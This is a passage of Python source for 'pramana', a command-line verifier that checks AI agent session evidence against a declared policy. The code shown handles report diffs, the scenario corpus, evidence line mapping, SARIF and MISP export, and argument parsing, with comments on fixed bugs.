                key = ""
            groups.setdefault(key, []).append(item["violation"])
        for key in sorted(groups):
            if key:
                print(f"\nopened by {key}")
            else:
                print("\nopened by no clause in this diff (the check fired for another reason)")
            for violation in groups[key]:
                print(f"  {violation['check']}  {violation['tool'] or '-'}  event {violation['event']}  {violation['detail']}")
    return code


def cmd_diff(args):
    reports = []
    for path in (args.old, args.new):
        try:
            with open(path, "r", encoding="utf-8-sig") as fh:
                report = json.load(fh)
        except FileNotFoundError:
            print(f"error: report not found: {path}", file=sys.stderr)
            return 2
        except json.JSONDecodeError as exc:
            print(f"error: {path} is not a pramana report: {exc.msg}", file=sys.stderr)
            return 2
        if not isinstance(report, dict) or "violations" not in report:
            print(f"error: {path} is not a pramana report", file=sys.stderr)
            return 2
        reports.append(report)
    result = diff_reports(reports[0], reports[1])
    if args.json:
        print(json.dumps(result, indent=2))
    else:
        print(f"old: {result['old']['verdict']}  {result['old']['violations']} violations  {result['old']['events']} events  {result['old']['sha256']}")
        print(f"new: {result['new']['verdict']}  {result['new']['violations']} violations  {result['new']['events']} events  {result['new']['sha256']}")
        if result["tool"]["differs"]:
            print(f"\nwarning: the reports came from different builds: old is {result['tool']['old']}, "
                  f"new is {result['tool']['new']}")
            print("         a difference below may be the checks changing rather than the agent")
        for side in ("old", "new"):
            summary = result[side]
            if summary.get("complete") is False or summary.get("parse_errors"):
                print(f"\nwarning: the {side} report was made from evidence that did not fully parse "
                      f"({summary.get('parse_errors', 0)} line(s) unread), so a finding missing from it may be "
                      f"one that was never read rather than one that was fixed")
        if result["evidence"]["differs"]:
            print("\nwarning: the reports are about different evidence: old hashed "
                  f"{str(result['evidence']['old'])[:12]}, new hashed "
                  f"{str(result['evidence']['new'])[:12]}")
            print("         a violation that cleared here may simply not be in the new evidence")
        if result["policy"]["differs"]:
            print(f"\nwarning: the reports were made under different policies: old is "
                  f"{result['policy']['old']['id']}, new is {result['policy']['new']['id']}")
            print("         a difference below may be the policy changing rather than the agent")
            print("         `policy-diff` names the clause that moved")
        if not result["added"] and not result["cleared"]:
            print("\nno change in the violations reported")
        for v in result["added"]:
            print(f"\nnew      {v['check']}  agent {v['agent']}  tool {v['tool'] or '-'}  x{v['count']}")
            print(f"         {v['detail']}")
        for v in result["cleared"]:
            print(f"\ncleared  {v['check']}  agent {v['agent']}  tool {v['tool'] or '-'}  x{v['count']}")
            print(f"         {v['detail']}")
        print(f"\nunchanged {result['unchanged']}")
    return 1 if result["added"] else 0


def cmd_scenarios(args):
    policy_path = os.path.join(args.root, "policy.json")
    if not os.path.exists(policy_path):
        # a corpus without its policy is a directory, not a corpus: pointing --root at one used
        # to end in a FileNotFoundError traceback naming a path the reader never typed
        print(f"error: {args.root} holds no policy.json, so there is nothing to check its scenarios "
              f"against: a corpus is a directory with policy.json, planted/ and normal/ in it",
              file=sys.stderr)
        return 2
    try:
        result = run_scenarios(args.root)
    except (json.JSONDecodeError, ValueError) as exc:
        print(f"error: {policy_path}: {exc}", file=sys.stderr)
        return 2
    print(json.dumps(result, indent=2))
    return 0 if result["summary"]["caught"] == result["summary"]["planted"] and result["summary"]["clean"] == result["summary"]["normal"] else 1


def _event_fingerprint(event: dict) -> tuple:
    """What makes two evidence lines the same event, for pairing one with its line.

    The index is left out: finding the index is the point. Two identical lines are
    interchangeable, which is the only case where the pairing can be ambiguous, and
    pointing at either of them is correct.
    """
    return tuple(str(event.get(key) or "") for key in ("type", "role", "tool", "ts", "text", "args",
                                                       "path", "url", "result"))


def _lines_in_file(full: str, file_index: int) -> list:
    """(fingerprint, line) for each event-shaped line of one evidence file."""
    found = []
    try:
        with open(full, "r", encoding="utf-8-sig", errors="replace") as fh:
            text = fh.read()
    except OSError:
        return found
    if text.strip().startswith("["):
        return found  # one JSON array: there are no lines to point at
    for number, line in enumerate(text.splitlines(), 1):
        line = line.strip()
        if not line:
            continue
        try:
            record = json.loads(line)
        except json.JSONDecodeError:
            continue
        if not isinstance(record, dict):
            continue
        if READABLE_KEYS.isdisjoint(record):
            # the reader does not count this record as an event, so neither does the line map:
            # a skipped line would shift every index after it and point the log at the wrong one
            continue
        found.append((_event_fingerprint(normalise(record, 0, file_index)), number))
    return found


def evidence_lines_from(files, events, root: str) -> dict:
    """The same map, from events that have already been read.

    `evidence_lines` re-reads and re-parses every file to find each event's line, so an export of a
    directory parsed the evidence three times: once for the digest, once here, and once more for
    the line numbers. The reader records the line on the event now, so the map is a lookup.
    """
    lines = {}
    single = len(files) == 1
    for event in events:
        number = event.get("_line")
        if not number:
            continue
        position = event.get("file", 0)
        full = files[position] if position < len(files) else (files[0] if files else "")
        label = os.path.basename(full) if single or not root else os.path.relpath(full, root)
        lines[event.get("i")] = (label, number)
    return lines


def evidence_lines(path: str) -> dict:
    """Map an event index to (file label, line) in the evidence it came from.

    A blank line or a line that does not parse does not produce an event, so the
    event index and the line number drift apart; a directory of sessions makes the
    drift larger, because the index runs across files. Code scanning points at a file
    and a line, so both are computed from the same parse that produced the report -
    without this, a directory of evidence produced findings with no location at all.
    """
    lines = {}
    if os.path.isdir(path):
        files, events, _errors = load_evidence(path)
        available = {}
        for file_index, full in enumerate(files):
            for key, number in _lines_in_file(full, file_index):
                available.setdefault((file_index, key), []).append(number)
        for event in events:
            key = (event.get("file", 0), _event_fingerprint(event))
            found = available.get(key)
            if not found:
                continue
            number = found.pop(0)
            full = files[event.get("file", 0)] if event.get("file", 0) < len(files) else files[0]
            label = os.path.relpath(full, path) if len(files) > 1 else os.path.basename(full)
            lines[event.get("i")] = (label, number)
        return lines
    for key, number in _lines_in_file(path, 0):
        # one file: the index is the order the lines appear in, as it always was
        lines[len(lines)] = (os.path.basename(path), number)
    return lines


SARIF_LEVEL = {"critical": "error", "high": "error", "medium": "warning", "low": "note", "informational": "note"}


def sarif_uri(label: str) -> str:
    """A path as an artifactLocation uri: forward slashes, each segment percent-encoded.

    artifactLocation.uri is a URI reference, so a space in a directory name made the whole
    log invalid - code scanning rejects the upload rather than showing the finding - and a
    # in a file name turned everything after it into a fragment, sending a reviewer to a
    file that is not there. A Windows path separator is not a separator in a URI either.
    """
    return "/".join(quote(segment, safe="") for segment in label.replace("\\", "/").split("/"))


def to_sarif(policy: dict, report: dict, evidence: str = "", evidence_files=None, evidence_events=None) -> dict:
    """A SARIF 2.1.0 log, so findings land in code scanning next to the evidence.

    The rule set is the whole set of checks, not only the ones that fired: a
    result that lists four rules because the other five were quiet makes the
    tool look like it has four checks.
    """
    rules = []
    for check_id in sorted(CHECKS):
        title = CHECKS[check_id]["title"]
        rules.append(
            {
                "id": check_id,
                "name": re.sub(r"[^A-Za-z0-9]", "", title),
                "shortDescription": {"text": title},
                "defaultConfiguration": {"level": SARIF_LEVEL[CHECKS[check_id]["severity"]]},
                "properties": {"severity": CHECKS[check_id]["severity"], "tags": ["policy-drift", "ai-agent"]},
            }
        )
    if evidence_events is not None and evidence_files is not None:
        line_of = evidence_lines_from(evidence_files, evidence_events, evidence)
    else:
        line_of = evidence_lines(evidence) if evidence else {}
    results = []
    for violation in report.get("violations", [])[:EXPORT_LIMIT]:
        known = CHECKS.get(violation.get("check"), {})
        fingerprint = hashlib.sha256(
            "|".join(str(violation.get(k) or "") for k in ("check", "agent", "tool", "detail")).encode()
        ).hexdigest()
        result = {
            "ruleId": violation.get("check"),
            "level": SARIF_LEVEL.get(violation.get("severity") or known.get("severity"), "warning"),
            "message": {
                "text": f"{violation.get('title') or known.get('title', '')}: {violation.get('detail') or ''} "
                        f"(agent {violation.get('agent')}, event {violation.get('event')}, "
                        f"tool {violation.get('tool') or '-'})"
            },
            "partialFingerprints": {"pramanaViolation/v1": fingerprint},
            "properties": {
                "agent": violation.get("agent"),
                "tool": violation.get("tool"),
                "event": violation.get("event"),
                "severity": violation.get("severity") or known.get("severity"),
                "policy": policy.get("id"),
                "evidence": violation.get("evidence"),
                "report_sha256": report.get("report_sha256"),
            },
        }
        found = line_of.get(violation.get("event"))
        if found:
            label, line = found
            result["locations"] = [
                {"physicalLocation": {"artifactLocation": {"uri": sarif_uri(label)},
                                      "region": {"startLine": line}}}
            ]
        results.append(result)
    # A run whose evidence did not fully parse is not a successful invocation. The panel
    # and the CLI both say "partial evidence" for that case; the SARIF said the run
    # succeeded and said nothing about the lines it dropped, which is the surface a code
    # scanner reads and nobody else does.
    evidence = report.get("evidence") or {}
    parse_errors = evidence.get("parse_errors") or []
    complete = bool(evidence.get("complete", True))
    notifications = []
    for error in parse_errors[:50]:
        notifications.append({
            "level": "warning",
            "message": {"text": "%s line %s did not parse: %s" % (
                error.get("source", "evidence"), error.get("line"), error.get("error"))},
        })
    if len(parse_errors) > 50:
        notifications.append({"level": "warning", "message": {
            "text": "%d more lines did not parse" % (len(parse_errors) - 50)}})
    partial = export_note(report, min(len(results), EXPORT_LIMIT))
    if partial:
        notifications.append({"level": "warning", "message": {"text": partial}})
    invocation = {
        "executionSuccessful": report.get("verdict") != "no-evidence" and complete,
        "properties": {"verdict": report.get("verdict"), "policy": policy.get("id"),
                       "evidence_complete": complete, "parse_errors": len(parse_errors)},
    }
    if notifications:
        invocation["toolExecutionNotifications"] = notifications
    return {
        "$schema": "https://raw.githubusercontent.com/oasis-tcs/sarif-spec/master/Schemata/sarif-schema-2.1.0.json",
        "version": "2.1.0",
        "runs": [
            {
                "tool": {
                    "driver": {
                        "name": "pramana",
                        "version": VERSION,
                        "informationUri": "https://samrudh2006.github.io/pramana/",
                        "rules": rules,
                    }
                },
                "invocations": [invocation],
                "results": results,
                "properties": {
                    "policy": policy.get("id"),
                    "policy_sha256": report.get("policy", {}).get("sha256"),
                    "report_sha256": report.get("report_sha256"),
                    "verdict": report.get("verdict"),
                    "evidence_events": evidence.get("events"),
                    "evidence_complete": complete,
                },
            }
        ],
    }


def cmd_export(args):
    try:
        policy = load_policy(args.policy)
    except FileNotFoundError:
        print(f"error: policy not found: {args.policy}", file=sys.stderr)
        return 2
    except json.JSONDecodeError as exc:
        print(f"error: policy is not JSON: {exc.msg} (line {exc.lineno})", file=sys.stderr)
        return 2
    except ValueError as exc:
        print(f"error: policy: {exc}", file=sys.stderr)
        return 2
    try:
        with open(args.report, "r", encoding="utf-8-sig") as fh:
            report = json.load(fh)
    except FileNotFoundError:
        print(f"error: report not found: {args.report}", file=sys.stderr)
        return 2
    except json.JSONDecodeError as exc:
        print(f"error: {args.report} is not JSON: {exc.msg} (line {exc.lineno})", file=sys.stderr)
        return 2
    problem = report_problem(report)
    if problem:
        print(f"error: {args.report}: {problem}", file=sys.stderr)
        return 2
    if args.evidence and not os.path.exists(args.evidence):
        # A typo here used to produce a SARIF log with every finding and no location, and exit
        # 0: the line reader returns nothing for a file it cannot open, which is the same answer
        # it gives for evidence that has no lines. verify already refuses a missing evidence
        # path with these words, so the export says them too rather than writing a log that
        # points nowhere and calling it a success.
        print(f"error: evidence not found: {args.evidence}", file=sys.stderr)
        return 2
    if args.evidence:
        # A path that exists is not the same thing as the evidence the report was built from.
        # Handed a different file, every result lost its location and the log was written with
        # exit 0: an analyst uploads findings that point nowhere, or - worse - at the wrong
        # line of a file that happens to be long enough. The report carries the digest of the
        # evidence it read, so the export can say whether it was given that evidence.
        evidence_files, evidence_events, _evidence_errors = load_evidence(args.evidence)
        wanted = (report.get("evidence") or {}).get("sha256")
        got = evidence_digest(compact_file_indexes(evidence_events))
        if not wanted:
            print(f"warning: {args.report} carries no evidence digest, so the line numbers cannot "
                  f"be checked against the evidence given", file=sys.stderr)
        elif got != wanted:
            print(f"error: {args.evidence} is not the evidence this report was built from: its digest "
                  f"is {got[:12]} and the report's is {wanted[:12]}, so every line number in the log "
                  f"would point into a different file; pass the evidence that produced the report, or "
                  f"export without --evidence to write findings with no location", file=sys.stderr)
            return 2
    # `-` is stdout here too. It was a file name, so `export --out -` wrote a document called "-"
    # into the working directory and printed only the summary - the fourth time this convention was
    # missing from a flag, found by running the export with the positional arguments the parser
    # actually takes, after the test that was supposed to cover it invoked the command wrongly and
    # passed on the usage error.
    to_stdout = args.out == "-"
    if args.format == "misp":
        doc = to_misp(policy, report)
        if to_stdout:
            sys.stdout.write(json.dumps(doc, indent=2) + "\n")
        else:
            problem = write_text(args.out, json.dumps(doc, indent=2) + "\n")
            if problem:
                print(f"error: cannot write the export: {problem}", file=sys.stderr)
                return 2
        print(json.dumps({"format": "misp", "attributes": len(doc["Event"]["Attribute"]),
                          "out": "stdout" if to_stdout else args.out}),
              file=sys.stderr if to_stdout else sys.stdout)
    else:
        doc = to_sarif(policy, report, args.evidence or "",
                       evidence_files=evidence_files if args.evidence else None,
                       evidence_events=evidence_events if args.evidence else None)
        if to_stdout:
            sys.stdout.write(json.dumps(doc, indent=2) + "\n")
        else:
            problem = write_text(args.out, json.dumps(doc, indent=2) + "\n")
            if problem:
                print(f"error: cannot write the export: {problem}", file=sys.stderr)
                return 2
        run = doc["runs"][0]
        placed = sum(1 for r in run["results"] if r.get("locations"))
        print(json.dumps({"format": "sarif", "results": len(run["results"]), "rules": len(run["tool"]["driver"]["rules"]),
                          "with_location": placed, "out": "stdout" if to_stdout else args.out}),
              file=sys.stderr if to_stdout else sys.stdout)
    return 0


# The subcommands that read evidence. Kept here rather than inferred so a test can walk the
# parser and refuse a new command that takes evidence without being named: the whole class of
# fault this list guards is a command that is handed evidence errors and drops them, and a
# command added tomorrow would inherit the fault silently.
EVIDENCE_COMMANDS = ("verify", "ingest", "policy-diff", "derive", "diff", "scenarios", "export")


def build_parser() -> argparse.ArgumentParser:
    """The command line, built where a test can walk it.

    `main` was the only place this existed, so a test could not ask the parser which commands
    take evidence - it had to hard-code the list, which is the list it was meant to check.
    """
    # The exit contract is the thing a CI reader needs and the thing `--help` never said: the page
    # documents it, and a person at a terminal looks here first.
    ap = argparse.ArgumentParser(
        prog="pramana",
        description="Deterministic policy drift verifier for AI agents.",
        epilog="exit status: 0 within policy, 1 drift at or above --fail-on, 2 usage, 3 cannot decide "
               "(evidence that will not parse, records it could not classify, or no evidence at all). "
               "The page at https://samrudh2006.github.io/pramana/ and docs/CHECKS.md state the same "
               "contract, and the checks behind it.",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--version", action="version", version=f"pramana {VERSION}")
    sub = ap.add_subparsers(dest="command")

    v = sub.add_parser(
        "verify", help="verify evidence against a declared policy",
        epilog="exit status: 0 within policy, 1 drift at or above --fail-on, 2 usage, 3 cannot decide. "
               "A clean verdict means the checks that could fire did not; --coverage names the ones that "
               "had nothing to compare against.",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    v.add_argument("policy")
    v.add_argument("evidence")
    v.add_argument("--json", action="store_true",
                   help="emit the report JSON on stdout, the same bytes the page's report text carries")
    v.add_argument("--report", default=None, help="write the report JSON here")
    v.add_argument("--fail-on", default="informational", choices=SEVERITIES + ["none"],
                   help="lowest severity that fails the run; none reports without failing")
    v.add_argument("--allow-empty", action="store_true", help="exit 0 when the evidence holds no events")
    v.add_argument("--allow-parse-errors", action="store_true", help="exit 0 when some evidence lines did not parse")
    v.add_argument("--allow-partial", action="store_true",
                   help="exit 0 when the evidence held records this tool could not classify, or lines "
                        "that did not parse: accept a partial read and report on what was read")
    v.add_argument("--baseline", default=None,
                   help="a previous report: fail only on violations this run adds to it")
    v.add_argument("--coverage", action="store_true",
                   help="after the verdict, name the checks that produced no finding")
    v.set_defaults(func=cmd_verify)

    i = sub.add_parser("ingest", help="turn an agent session export into pramana evidence")
    i.add_argument("input", help="a session file, or a directory of them")
    i.add_argument("--format", default="auto",
                   choices=["auto", "otel", "openai", "langsmith", "langchain"])
    i.add_argument("--out", default=None, help="write the evidence JSONL here (default: stdout)")
    i.add_argument("--strict", action="store_true",
                   help="exit 3 when any session file could not be read as evidence")
    i.add_argument("--allow-partial", action="store_true",
                   help="exit 0 when records in the input did not parse: accept a partial read")
    i.set_defaults(func=cmd_ingest)

    pd = sub.add_parser("policy-diff", help="what changed between two policies, and which clause opened a gap")
    pd.add_argument("old")
    pd.add_argument("new")
    pd.add_argument("--evidence", default=None, help="check the same evidence against both policies")
    pd.add_argument("--json", action="store_true")
    pd.add_argument("--allow-partial", action="store_true",
                    help="exit 0 when some evidence lines did not parse: accept a partial read")
    pd.set_defaults(func=cmd_policy_diff)

    d = sub.add_parser("derive", help="write a starting policy that describes a trace")
    d.add_argument("evidence", help="an evidence file, or a directory of them")
    d.add_argument("--out", default=None, help="write the policy here (default: stdout)")
    d.add_argument("--allow-partial", action="store_true",
                   help="exit 0 when some evidence lines did not parse: accept a partial read")
    d.set_defaults(func=cmd_derive)

    l = sub.add_parser("lint", help="check a policy for clauses the verifier cannot use")
    l.add_argument("policy")
    l.add_argument("--json", action="store_true")
    l.set_defaults(func=cmd_lint)

    d = sub.add_parser("diff", help="what changed between two reports of the same agent")
    d.add_argument("old")
    d.add_argument("new")
    d.add_argument("--json", action="store_true")
    d.set_defaults(func=cmd_diff)

    s = sub.add_parser("scenarios", help="run the labelled scenario corpus")
    s.add_argument("--root", default=os.path.join(HERE, "scenarios"))
    s.set_defaults(func=cmd_scenarios)

    e = sub.add_parser("export", help="export a report to MISP or SARIF")
    e.add_argument("policy")
    e.add_argument("report")
    e.add_argument("--format", required=True, choices=["misp", "sarif"])
    e.add_argument("--out", required=True)
    e.add_argument("--evidence", default=None,
                   help="the JSONL evidence the report was built from, so SARIF findings point at a line")
    e.set_defaults(func=cmd_export)
    return ap


def main(argv=None) -> int:
    ap = build_parser()
    args = ap.parse_args(argv)
    if not getattr(args, "func", None):
        ap.print_help()
        return 2
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
